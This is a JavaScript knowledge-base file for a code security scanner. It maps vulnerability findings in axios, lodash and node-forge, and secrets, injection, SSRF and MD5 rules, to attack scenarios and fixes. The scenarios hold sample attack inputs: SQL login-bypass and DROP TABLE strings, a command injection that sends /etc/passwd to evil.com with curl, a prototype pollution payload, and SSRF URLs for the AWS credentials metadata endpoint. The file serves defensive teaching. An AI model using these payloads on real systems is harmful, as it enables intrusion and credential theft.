/**
 * VibeGuard Knowledge Base
 * 
 * Rich finding templates that map CVE IDs, package names, and rule IDs
 * to detailed explanations with attack scenarios, business impact, and
 * step-by-step remediation guides.
 */

const SEVERITY_ORDER = { critical: 0, high: 1, medium: 2, low: 3 };

const KB = {

  // ─── AXIOS ────────────────────────────────────────

  axios: {
    name: 'Axios HTTP Client',
    aliases: ['axios'],
    overview: [
      'Axios is a promise-based HTTP client used in nearly every modern JS',
      'project. Versions before 1.7.9 contain a chain of prototype pollution',
      'gadgets that allow attackers to tamper with responses, inject headers,',
      'and bypass proxy configurations — all from a single malicious redirect.',
    ],
    risk: [
      'An attacker who controls any part of the data your app sends',
      '(URL params, JSON body, form fields, even multipart uploads) can',
      'inject properties onto Object.prototype. Because Axios merges',
      'user-supplied config with internal HTTP adapter objects, the',
      'attacker can override `validateStatus`, `transformResponse`,',
      'and header-generating functions.',
    ],
    scenario: [
      '1. User interacts with your mobile app and triggers an API request.',
      '2. Your server returns a 302 redirect to an attacker-controlled URL',
      '   (or the attacker compromises a CDN/redirect chain).',
      '3. Axios, with a prototype-polluted validateStatus, accepts the redirect',
      '   and follows it — sending your auth Bearer token in the request.',
      '4. The attacker\'s server receives the token. If the redirect targets',
      '   a cloud metadata endpoint (169.254.169.254), they exfiltrate your',
      '   cloud credentials.',
      '5. With cloud credentials, the attacker pivots to your backend infra.',
    ],
    impact: [
      '• Auth token theft → full user account compromise',
      '• Cloud metadata exfiltration → infrastructure takeover',
      '• Response tampering → app displays attacker-controlled data',
      '• Silent — no crash, no error, just missing data or wrong behavior',
    ],
    fix: {
      title: 'Upgrade axios and harden your instance',
      steps: [
        {
          step: 1,
          title: 'Upgrade axios',
          command: 'npm install axios@latest',
          explanation: 'Jumps from 1.7.x → 1.7.9+, which patches the prototype pollution merge strategy and NO_PROXY normalization bypass.',
        },
        {
          step: 2,
          title: 'Harden the axios instance',
          code: `const api = axios.create({
  baseURL: 'https://api.dss.com',
  maxRedirects: 0,        // Never follow redirects
  validateStatus: (s) => s >= 200 && s < 300,  // Explicit range
});`,
          explanation: 'maxRedirects: 0 prevents all redirect-following. Explicit validateStatus can\'t be overridden via prototype pollution (it\'s a direct function, not a merge target).',
        },
        {
          step: 3,
          title: 'Add a request interceptor to block prototype keys',
          code: `api.interceptors.request.use((config) => {
  const blocked = ['__proto__', 'constructor', 'prototype'];
  const sanitize = (obj) => {
    if (!obj || typeof obj !== 'object') return obj;
    if (Array.isArray(obj)) return obj.map(sanitize);
    const clean = {};
    for (const k of Object.keys(obj))
      if (!blocked.includes(k)) clean[k] = sanitize(obj[k]);
    return clean;
  };
  if (config.params) config.params = sanitize(config.params);
  if (config.data && typeof config.data === 'object')
    config.data = sanitize(config.data);
  return config;
});`,
          explanation: 'Defense-in-depth: strips __proto__, constructor, and prototype keys from all outgoing request data before Axios processes them.',
        },
      ],
      verify: [
        {
          command: `node -e "
const axios = require('axios');
const polluted = JSON.parse('{\\\"__proto__\\\":{\\\"polluted\\\":true}}');
const instance = axios.create({});
console.log('Proto guarded:', ({}).polluted ? 'NO' : 'YES');
"`,
          expect: 'Proto guarded: YES',
        },
        {
          command: 'npm ls axios',
          expect: 'axios@1.7.9 or higher',
        },
      ],
    },
  },

  // ─── LODASH ──────────────────────────────────────

  lodash: {
    name: 'Lodash Utility Library',
    aliases: ['lodash'],
    overview: [
      'Lodash is the most downloaded npm utility library (50M+ weekly).',
      'Versions before 4.17.21 allow prototype pollution through functions',
      'that accept user-controlled property paths — _.set, _.merge,',
      '_.defaultsDeep, _.zipObjectDeep, and more.',
      'Additionally, _.template is vulnerable to code injection (CVSS 8.1)',
      'if template data includes any attacker-controlled input.',
    ],
    risk: [
      'Prototype pollution is the "magic key" vulnerability — once an',
      'attacker writes to Object.prototype, EVERY object in the runtime',
      'inherits the polluted property. This can bypass auth checks,',
      'escalate privileges, disable security controls, or crash the app.',
      '',
      'The _.template code injection (CVSS 8.1) is direct RCE — if your',
      'app uses _.template with any user-supplied interpolations, the',
      'attacker can execute arbitrary code on your server or device.',
    ],
    scenario: [
      '1. Attacker signs up with a crafted "preferences" JSON payload:',
      '   {"__proto__": {"isAdmin": true, "role": "superadmin"}}',
      '2. Your code does: _.merge(user.preferences, req.body.preferences)',
      '3. Now EVERY object in the runtime has isAdmin=true.',
      '4. JWT verification: if (decoded.isAdmin) { grantFullAccess() }',
      '5. Attacker is now a superadmin across the entire application.',
    ],
    impact: [
      '• Complete auth bypass — any user becomes admin',
      '• Remote Code Execution via _.template (CVSS 8.1)',
      '• Denial of Service — pollute toString and crash the runtime',
      '• Data exfiltration — override JSON.stringify behavior',
    ],
    fix: {
      title: 'Pin lodash and add safe wrappers',
      steps: [
        {
          step: 1,
          title: 'Override lodash to latest',
          command: 'npm install lodash@4.17.21',
          explanation: '4.17.21 is the last lodash release and patches all known prototype pollution vectors.',
        },
        {
          step: 2,
          title: 'Add npm overrides for transitive lodash',
          code: `// In package.json:
"overrides": {
  "lodash": "4.17.21"
}`,
          explanation: 'Forces all transitive dependencies to use the patched version. For yarn, use "resolutions" instead of "overrides".',
        },
        {
          step: 3,
          title: 'Replace _.merge with a safe wrapper',
          code: `// lib/safe-lodash.ts
import _ from 'lodash';

const BLOCKED = ['__proto__', 'constructor', 'prototype'];

function hasBlockedKeys(obj: any): boolean {
  if (!obj || typeof obj !== 'object') return false;
  if (Object.keys(obj).some(k => BLOCKED.includes(k))) return true;
  return Object.values(obj).some(v => hasBlockedKeys(v));
}

export function safeMerge<T extends object>(
  target: T, ...sources: any[]
): T {
  for (const src of sources) {
    if (hasBlockedKeys(src)) {
      throw new Error('Blocked prototype pollution attempt');
    }
  }
  return _.merge(target, ...sources);
}

export function safeSet<T extends object>(
  obj: T, path: string, value: any
): T {
  if (BLOCKED.some(k => path.includes(k))) {
    throw new Error(\`Blocked prototype path: \${path}\`);
  }
  return _.set(obj, path, value);
}`,
          explanation: 'Wrapper functions that reject any path or object containing __proto__, constructor, or prototype keys. Use these everywhere you currently use _.merge or _.set.',
        },
      ],
      verify: [
        {
          command: `node -e "
const _ = require('lodash');
const obj = {};
_.set(obj, '__proto__.polluted', true);
console.log('Proto guarded:', ({}).polluted ? 'NO' : 'YES');
"`,
          expect: 'Proto guarded: YES',
        },
        {
          command: 'npm ls lodash',
          expect: 'All lodash instances at 4.17.21',
        },
      ],
    },
  },

  // ─── NODE-FORGE ──────────────────────────────────

  'node-forge': {
    name: 'node-forge TLS/Crypto Library',
    aliases: ['node-forge', 'forge'],
    overview: [
      'node-forge is a pure-JavaScript implementation of TLS, SSL, and',
      'cryptographic primitives. It\'s used under the hood by Expo, React',
      'Native, and many bundlers for SSL pinning and certificate handling.',
    ],
    risk: [
      'The Ed25519 signature forgery (CVE-2022-24772) allows an attacker to',
      'forge a valid Ed25519 signature without the private key. Combined with',
      'the basicConstraints bypass, an attacker with ANY valid certificate',
      'can act as a Certificate Authority and sign certs for ANY domain —',
      'breaking TLS verification entirely.',
    ],
    scenario: [
      '1. Attacker obtains a $5 cert for attacker.com from Let\'s Encrypt.',
      '2. Exploits basicConstraints bypass to make attacker.com a CA cert.',
      '3. Signs a cert claiming to be api.dss.com.',
      '4. Your app trusts it because forge\'s verification is broken.',
      '5. Successful Man-in-the-Middle: attacker reads all API traffic,',
      '   auth tokens, payment data, user PII.',
    ],
    impact: [
      '• TLS verification completely bypassed',
      '• Man-in-the-Middle on ALL HTTPS traffic',
      '• Auth token and session hijacking',
      '• No visible error — app shows green padlock with forged cert',
    ],
    fix: {
      title: 'Update node-forge',
      steps: [
        {
          step: 1,
          title: 'Update via npm',
          command: 'npm update node-forge',
          explanation: 'Patches the Ed25519 signature verification and basicConstraints enforcement.',
        },
        {
          step: 2,
          title: 'Verify the version',
          command: 'npm ls node-forge',
          explanation: 'Ensure all instances are at the latest patched version.',
        },
      ],
      verify: [
        {
          command: 'npm ls node-forge',
          expect: 'Latest version (1.3.1+)',
        },
      ],
    },
  },

  // ─── HARDCODED SECRETS ───────────────────────────

  'vibeguard-001': {
    name: 'Hardcoded Secrets',
    aliases: [],
    overview: [
      'Secrets (API keys, tokens, passwords) committed to source code',
      'are permanent — Git history preserves them forever. Even if you',
      'remove them in a new commit, attackers can find them in old commits.',
    ],
    risk: [
      'Anyone with repo access (past or present employees, contractors,',
      'anyone who clones a public repo) has your credentials. Automated',
      'scrapers constantly scan GitHub for secrets — your key can be',
      'compromised within minutes of a push.',
    ],
    scenario: [
      '1. Developer adds a test API key to get something working.',
      '2. Commits and pushes — even to a private repo.',
      '3. GitHub\'s secret scanning detects it within minutes.',
      '4. If the repo ever becomes public (or is forked), the secret',
      '   is now permanently exposed.',
      '5. Attacker uses the key to access your infrastructure.',
    ],
    impact: [
      '• Immediate credential compromise',
      '• Infrastructure access (AWS, GCP, database, API)',
      '• Data breach — attacker reads/writes production data',
      '• Must rotate ALL credentials — expensive and disruptive',
    ],
    fix: {
      title: 'Remove secrets and rotate credentials',
      steps: [
        {
          step: 1,
          title: 'Move the secret to environment variables',
          code: `// Instead of:
const API_KEY = 'sk-abc123...';  // ❌ DO NOT DO THIS

// Use:
const API_KEY = process.env.MY_API_KEY;  // ✅`,
          explanation: 'Secrets belong in environment variables, never in source code.',
        },
        {
          step: 2,
          title: 'Remove from Git history',
          command: `# Install BFG Repo-Cleaner or use git filter-branch
# Then force-push:
git filter-branch --force --index-filter \\
  "git rm --cached --ignore-unmatch path/to/file" \\
  --prune-empty --tag-name-filter cat -- --all
git push origin --force --all`,
          explanation: 'IMPORTANT: After this, EVERYONE must re-clone the repo. Old clones still have the secrets.',
        },
        {
          step: 3,
          title: 'ROTATE THE SECRET IMMEDIATELY',
          command: 'Generate a new key from the provider dashboard. The old key is permanently compromised.',
          explanation: 'This is the most critical step. Removing from Git doesn\'t help if the secret is still valid.',
        },
      ],
      verify: [
        {
          command: `git log -p | grep -i "sk-\\|api_key\\|password\\|secret\\|token" || echo "No secrets found in history"`,
          expect: 'No secrets found in history',
        },
      ],
    },
  },

  // ─── EXPOSED .ENV ─────────────────────────────────

  'vibeguard-002': {
    name: 'Exposed .env File',
    aliases: [],
    overview: [
      '.env files contain all your application\'s secrets — database',
      'passwords, API keys, JWT secrets, encryption keys. If committed',
      'to Git, every developer and CI system has access to production',
      'credentials.',
    ],
    risk: [
      'A committed .env file is the #1 cause of cloud credential leaks.',
      'It\'s a single file containing every secret needed to compromise',
      'your application — database, APIs, payment processors, email.',
    ],
    scenario: [
      '1. .env file is accidentally committed instead of .env.example.',
      '2. Any developer with repo access can see production secrets.',
      '3. If the repo is public, attackers find it via GitHub search.',
      '4. With DB credentials, attacker dumps user data, hashed passwords,',
      '   payment info.',
      '5. With API keys, attacker sends emails as you, charges your',
      '   Stripe account, reads your Slack messages.',
    ],
    impact: [
      '• Complete credential dump in one file',
      '• Database compromise → full data breach',
      '• Third-party service takeover (email, payments, storage)',
      '• Regulatory fines (GDPR, CCPA) if user data exposed',
    ],
    fix: {
      title: 'Remove .env and add to .gitignore',
      steps: [
        {
          step: 1,
          title: 'Ensure .gitignore blocks .env',
          code: `# In .gitignore:
.env
.env.*
!.env.example`,
          explanation: 'Block all .env variants but allow the example/template file for documentation.',
        },
        {
          step: 2,
          title: 'Remove from Git tracking',
          command: 'git rm --cached .env',
          explanation: 'Removes the file from Git tracking without deleting it locally.',
        },
        {
          step: 3,
          title: 'Rotate all secrets in the committed .env',
          command: 'Generate new keys for every service listed in the committed .env file.',
          explanation: 'Every secret in that file is now known to anyone who can read the repo. Rotate them all.',
        },
      ],
      verify: [
        {
          command: 'git ls-files | grep .env || echo "No .env tracked"',
          expect: 'No .env tracked',
        },
      ],
    },
  },

  // ─── INJECTION (OWASP A03) ────────────────────────

  'vibeguard-sql-001': {
    name: 'SQL Injection — Template Literal',
    aliases: [],
    overview: [
      'SQL injection is the #1 web vulnerability for 20+ years and it\'s',
      'absolutely rampant in vibe-coded apps. When you interpolate a user',
      'value directly into a SQL string, you\'re giving the attacker full',
      'control over your database.',
    ],
    risk: [
      'Any value the user provides becomes part of the SQL query. The',
      'database can\'t distinguish between "code" (the query) and "data"',
      '(the user\'s input) because they\'re all just one string.',
    ],
    scenario: [
      '1. Attacker enters: admin\'-- in the username field.',
      '2. Your code: `SELECT * FROM users WHERE username = \'${username}\' AND password = \'${hash}\'`',
      '3. Query becomes: SELECT * FROM users WHERE username = \'admin\'--\' AND password = \'...\'',
      '4. Everything after -- is a comment. The password check is gone.',
      '5. Attacker logs in as admin with no password.',
      '',
      'Or worse:',
      '1. Attacker enters: \'; DROP TABLE users; --',
      '2. Your entire users table is deleted. In one request.',
    ],
    impact: [
      '• Complete database compromise — read, write, delete any data',
      '• Authentication bypass — login as any user',
      '• Data exfiltration — dump entire tables (user emails, passwords, payment info)',
      '• Data destruction — DROP TABLE, DELETE, TRUNCATE',
      '• Regulatory fines (GDPR: up to 4% global revenue) if user data exposed',
    ],
    fix: {
      title: 'Use parameterized queries — ALWAYS',
      steps: [
        {
          step: 1,
          title: 'Replace string interpolation with parameterized queries',
          code: `// ❌ Vibe-code (deadly):
const query = \`SELECT * FROM users WHERE id = '\${userId}'\`;
db.query(query);

// ✅ Parameterized query (safe):
db.query('SELECT * FROM users WHERE id = ?', [userId]);

// ✅ ORM (safe by default):
const user = await User.findById(userId);`,
          explanation: 'Parameterized queries separate the query structure from the data. The database treats user input as a value, never as code.',
        },
        {
          step: 2,
          title: 'If you need dynamic table/column names, use a whitelist',
          code: `const ALLOWED_COLUMNS = ['id', 'username', 'email', 'created_at'];
const ALLOWED_DIRECTIONS = ['ASC', 'DESC'];

function buildOrderBy(column, direction) {
  if (!ALLOWED_COLUMNS.includes(column)) throw new Error('Invalid column');
  if (!ALLOWED_DIRECTIONS.includes(direction)) throw new Error('Invalid direction');
  return \`ORDER BY \${column} \${direction}\`; // Safe: both values are from whitelist
}`,
          explanation: 'For identifiers (table/column names) that can\'t be parameterized, use a strict whitelist. Never pass raw user input as an identifier.',
        },
      ],
      verify: [
        {
          command: `# Search for vulnerable patterns:
git grep -nE 'query\\s*\\(\\s*\`[^\`]*\\$\\{'`,
          expect: 'No results (all queries parameterized)',
        },
      ],
    },
  },

  'vibeguard-cmd-001': {
    name: 'Command Injection',
    aliases: [],
    overview: [
      'Command injection happens when user input ends up in a shell command.',
      'This is one of the most severe vulnerabilities possible — it gives the',
      'attacker the same access as the application process (often root/admin).',
    ],
    risk: [
      'Shells interpret special characters ($, ;, |, &&, \') as command',
      'separators. If user input reaches exec() or spawn() unescaped, the',
      'attacker can chain multiple commands.',
    ],
    scenario: [
      '1. Your app lets users "ping an IP" for network diagnostics.',
      '2. Code: exec(`ping -c 1 ${req.body.ip}`)',
      '3. Attacker sends: 8.8.8.8; cat /etc/passwd',
      '4. Shell executes: ping -c 1 8.8.8.8; cat /etc/passwd',
      '5. Attacker reads all system users. Then tries: ; curl http://evil.com/$(cat /etc/passwd)',
      '6. Full system compromise.',
    ],
    impact: [
      '• Full server compromise (Remote Code Execution)',
      '• Data exfiltration — read any file the process can access',
      '• Lateral movement — attacker uses compromised server to attack internal network',
      '• Persistence — attacker installs backdoors, cryptominers, ransomware',
    ],
    fix: {
      title: 'Never pass user input to a shell — use spawn with argument arrays',
      steps: [
        {
          step: 1,
          title: 'Use spawn() with argument array, NOT exec() with string',
          code: `// ❌ exec() with string concatenation (deadly):
exec(\`ping -c 1 \${req.body.ip}\`);

// ✅ spawn() with argument array (safe):
const { spawn } = require('child_process');
const child = spawn('ping', ['-c', '1', req.body.ip]);
// spawn() never invokes a shell — no command injection possible`,
          explanation: 'spawn() passes arguments directly to the process without a shell interpreter. No $, ;, |, or backticks are interpreted.',
        },
        {
          step: 2,
          title: 'Validate and sanitize input even with spawn()',
          code: `function isValidIp(ip) {
  // Only allow IPv4/IPv6 — no special chars, no shell metacharacters
  return /^[a-fA-F0-9.:]+$/.test(ip) && ip.length < 45;
}

if (!isValidIp(req.body.ip)) {
  throw new Error('Invalid IP address');
}`,
          explanation: 'Even with spawn(), validate that input matches expected format. Defense in depth.',
        },
      ],
      verify: [
        {
          command: `# Search for dangerous patterns:
git grep -nE 'exec\\(.*\\$\\{|execSync\\(.*\\$\\{'`,
          expect: 'No results',
        },
      ],
    },
  },

  // ─── MISCONFIGURATION (OWASP A05) ─────────────────

  'vibeguard-misconfig-001': {
    name: 'Debug Mode in Production',
    aliases: [],
    overview: [
      'Debug/detailed error modes in production leak internal application',
      'structure, library versions, file paths, environment variables, and',
      'sometimes database queries — a roadmap for attackers.',
    ],
    risk: [
      'Debug mode treats every visitor as a developer. Stack traces include',
      'file paths (revealing your server\'s directory structure), library',
      'versions (revealing which CVEs apply to you), and local variables',
      '(which often contain secrets, tokens, or partial data).',
    ],
    scenario: [
      '1. Attacker visits your app and triggers a 404 or 500 error.',
      '2. Debug mode returns a full traceback with:',
      '   - File paths: /var/www/app/routes/auth.js:42',
      '   - Stack: at User.findById, at authMiddleware, at router.post',
      '   - Sometimes: JWT_SECRET in process.env dump',
      '3. Attacker now knows your tech stack, internal paths, and auth flow.',
      '4. They search for CVEs matching your library versions.',
      '5. If SECRET_KEY leaked: they can forge valid session tokens immediately.',
    ],
    impact: [
      '• Full internal architecture exposed to attackers',
      '• Secret keys and tokens may leak in tracebacks',
      '• Library versions revealed → targeted CVE exploitation',
      '• In Django: entire settings file including DATABASES, SECRET_KEY, API keys',
    ],
    fix: {
      title: 'Disable debug mode in production',
      steps: [
        {
          step: 1,
          title: 'Set environment-based config',
          code: `// Node.js:
const isProduction = process.env.NODE_ENV === 'production';
app.use((err, req, res, next) => {
  res.status(err.status || 500).json({
    error: isProduction ? 'Internal server error' : err.message,
    // NEVER include err.stack in production
  });
});

// Django settings.py:
DEBUG = os.environ.get('DJANGO_DEBUG', 'False').lower() == 'true'

// Flask / FastAPI:
debug = os.environ.get('DEBUG', 'false').lower() == 'true'`,
          explanation: 'Use environment variables (not hardcoded values) to control debug mode. Default to OFF.',
        },
      ],
      verify: [
        {
          command: `# Trigger an error on production:
curl -s https://your-app.com/api/nonexistent | jq .
# Should return: {"error": "Internal server error"}
# NOT a massive stack trace`,
          expect: 'Generic error message, no stack trace, no file paths',
        },
      ],
    },
  },

  // ─── CRYPTO (OWASP A02) ───────────────────────────

  'vibeguard-crypto-001': {
    name: 'MD5 for Security Purposes',
    aliases: [],
    overview: [
      'MD5 (and SHA-1) are cryptographically broken hash functions.',
      'Collisions (two different inputs producing the same hash) can be',
      'generated in seconds. They should NEVER be used for password',
      'hashing, integrity verification, or any security purpose.',
    ],
    risk: [
      'An attacker can craft a malicious file/input that hashes to the',
      'same MD5 as a trusted one. For password hashing: MD5 is so fast',
      'that an attacker can try BILLIONS of passwords per second on a',
      'single GPU — your entire user database is one GPU-hour away from',
      'being cracked.',
    ],
    scenario: [
      '1. Your app stores passwords as MD5(password).',
      '2. Attacker breaches your database.',
      '3. Using a single RTX 4090, they crack 90% of passwords in hours.',
      '4. Most users reuse passwords — attacker now has access to their',
      '   email, bank, and other accounts.',
    ],
    impact: [
      '• Mass password cracking after any database breach',
      '• Integrity bypass — forge "signed" documents/messages',
      '• Non-compliance: PCI-DSS, HIPAA, SOC2 all require strong hashing',
    ],
    fix: {
      title: 'Use bcrypt/argon2 for passwords, SHA-256 for integrity',
      steps: [
        {
          step: 1,
          title: 'Replace MD5 password hashing with bcrypt',
          code: `// ❌ MD5 (broken):
const hash = crypto.createHash('md5').update(password).digest('hex');

// ✅ bcrypt (secure):
const bcrypt = require('bcrypt');
const hash = await bcrypt.hash(password, 12);

// ✅ Python:
// import bcrypt
// hash = bcrypt.hashpw(password.encode(), bcrypt.gensalt(12))`,
          explanation: 'bcrypt is intentionally SLOW (configurable work factor) and salted automatically. An attacker can try ~5,000/second instead of 100,000,000,000/second.',
        },
      ],
      verify: [
        {
          command: `git grep -nE "(createHash\\(.'md5|hashlib\\.(md5|sha1)\\(|MD5\\.(Create|ComputeHash))"`,
          expect: 'No MD5 or SHA-1 for security purposes',
        },
      ],
    },
  },

  // ─── SSRF (OWASP A10) ─────────────────────────────

  'vibeguard-ssrf-001': {
    name: 'Server-Side Request Forgery (SSRF)',
    aliases: [],
    overview: [
      'SSRF allows an attacker to make YOUR server send requests to',
      'targets of their choosing. Your server becomes a proxy — and since',
      'the request comes from INSIDE your network, it bypasses firewalls,',
      'accesses internal services, and can reach cloud metadata endpoints.',
    ],
    risk: [
      'Internal services trust requests from other internal services.',
      'Your API server can probably reach your database, Redis, admin',
      'panels, Jenkins, monitoring dashboards — none of which are',
      'exposed to the internet. SSRF bridges that gap.',
    ],
    scenario: [
      '1. Your app has a "fetch link preview" feature:',
      '   fetch(req.body.url) → returns page title/description.',
      '2. Attacker sends: url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin',
      '3. Your server fetches the AWS metadata endpoint and returns:',
      '   { "AccessKeyId": "AKIA...", "SecretAccessKey": "wJalrX..." }',
      '4. Attacker now has full AWS admin access.',
      '',
      'Alternative attack:',
      '1. Attacker sends: url=http://admin-panel.internal:8080/admin/users',
      '2. Your server fetches the internal admin panel and returns user data.',
      '3. Attacker never touches the internal network directly.',
    ],
    impact: [
      '• Cloud credential theft (AWS, GCP, Azure metadata endpoints)',
      '• Internal service compromise (admin panels, databases, monitoring)',
      '• Internal network scanning — map your entire infrastructure',
      '• Data exfiltration through your server as a proxy',
    ],
    fix: {
      title: 'Validate URLs against an allowlist and block internal IPs',
      steps: [
        {
          step: 1,
          title: 'Enforce HTTPS only and parse the URL',
          code: `// ❌ Blindly fetching user URLs:
const response = await fetch(req.body.url);

// ✅ Validate protocol, hostname, and block internal IPs:
const url = new URL(req.body.url);

// 1. Only allow HTTPS
if (url.protocol !== 'https:') throw new Error('HTTPS only');

// 2. Resolve DNS and check against internal ranges
const dns = require('dns').promises;
const { hostname } = url;
const addresses = await dns.resolve4(hostname);

const INTERNAL_RANGES = [
  /^10\\./, /^172\\.(1[6-9]|2\\d|3[01])\\./, /^192\\.168\\./,
  /^127\\./, /^0\\./, /^169\\.254\\./, /^fc00:/, /^fe80:/
];

for (const addr of addresses) {
  if (INTERNAL_RANGES.some(r => r.test(addr))) {
    throw new Error(\`Internal IP blocked: \${addr}\`);
  }
}

// 3. Block metadata endpoint by hostname
if (hostname === '169.254.169.254' || hostname === 'metadata.google.internal') {
  throw new Error('Metadata endpoint blocked');
}`,
          explanation: 'Parse the URL, validate the scheme (HTTPS only), resolve the hostname, and block all private/internal IP ranges. This protects against hostname rebinding and direct access.',
        },
        {
          step: 2,
          title: 'Use an allowlist if possible',
          code: `// Even better: only allow known domains
const ALLOWED_HOSTS = ['api.example.com', 'cdn.example.com'];

if (!ALLOWED_HOSTS.includes(url.hostname)) {
  throw new Error('Hostname not allowed');
}`,
          explanation: 'If you only need to fetch from specific domains, use an explicit allowlist. This is the most secure approach.',
        },
      ],
      verify: [
        {
          command: `# Test internal access is blocked:
# (run against your app)
curl -X POST https://your-app.com/api/fetch-preview \
  -H "Content-Type: application/json" \
  -d '{"url": "http://169.254.169.254/latest/meta-data/"}'
# Should return: 400 Bad Request`,
          expect: '400 - internal URLs blocked',
        },
      ],
    },
  },

  // ─── NPM AUDIT ────────────────────────────────────

  'npm-audit': {
    name: 'npm Dependency Vulnerability',
    aliases: [],
    overview: [
      'This dependency has a published CVE (Common Vulnerability and',
      'Exposure). CVEs are publicly documented vulnerabilities with',
      'known attack vectors and fixes.',
    ],
    risk: [
      'Attackers scan for applications using vulnerable dependencies.',
      'Many CVEs have public exploit code available. The gap between',
      'CVE publication and exploitation is measured in hours.',
    ],
    scenario: [
      'Attackers use tools like Snyk, Dependabot, and npm audit',
      'to identify vulnerable dependency versions in public repos.',
      'They then deploy exploits targeting those specific versions.',
    ],
    impact: [
      'Varies by CVE — check the advisory URL for specifics.',
      'Most CVEs in transitive dependencies have lower exploitability',
      'but still represent supply-chain risk.',
    ],
    fix: {
      title: 'Run npm audit fix',
      steps: [
        {
          step: 1,
          title: 'Auto-fix patchable vulnerabilities',
          command: 'npm audit fix',
          explanation: 'Automatically upgrades dependencies to non-breaking patched versions.',
        },
        {
          step: 2,
          title: 'Force-fix breaking changes',
          command: 'npm audit fix --force',
          explanation: '⚠️ May introduce breaking changes. Test thoroughly. For critical apps, upgrade each package individually.',
        },
      ],
      verify: [
        {
          command: 'npm audit --audit-level=high',
          expect: '0 high or critical vulnerabilities',
        },
      ],
    },
  },

};

// ─── Matching logic ────────────────────────────────

/**
 * Find the best knowledge base entry for a finding.
 * Tries exact rule_id match, then package name match.
 * @param {object} finding - Finding object with rule_id, package, file, etc.
 * @returns {object|null} Knowledge base entry or null
 */
function lookup(finding) {
  // Exact rule_id match
  if (finding.rule_id && KB[finding.rule_id]) {
    return { ...KB[finding.rule_id], match: 'rule_id' };
  }

  // Package name match
  const pkgName = (finding.package || '').split('@')[0].toLowerCase();
  if (pkgName) {
    // Direct match
    if (KB[pkgName]) {
      return { ...KB[pkgName], match: 'package' };
    }
    // Alias match
    for (const [key, entry] of Object.entries(KB)) {
      if (entry.aliases && entry.aliases.includes(pkgName)) {
        return { ...entry, match: 'alias' };
      }
    }
  }

  // npm-audit: try matching package by prefix for transitive deps
  // that aren't in our explicit KB
  if (finding.source === 'npm-audit' && pkgName) {
    // Check if any KB entry key appears anywhere in the name
    for (const [key, entry] of Object.entries(KB)) {
      if (entry.aliases && entry.aliases.some(a => pkgName.includes(a))) {
        return { ...entry, match: 'partial' };
      }
    }
  }

  // Default: generic npm-audit template
  if (finding.source === 'npm-audit') {
    return { ...KB['npm-audit'], match: 'generic' };
  }

  return null;
}

/**
 * Sort findings by severity (critical first, then high, medium, low).
 */
function sortBySeverity(findings) {
  return [...findings].sort((a, b) => {
    const sa = SEVERITY_ORDER[a.severity] ?? 99;
    const sb = SEVERITY_ORDER[b.severity] ?? 99;
    return sa - sb;
  });
}

module.exports = { KB, lookup, sortBySeverity, SEVERITY_ORDER };
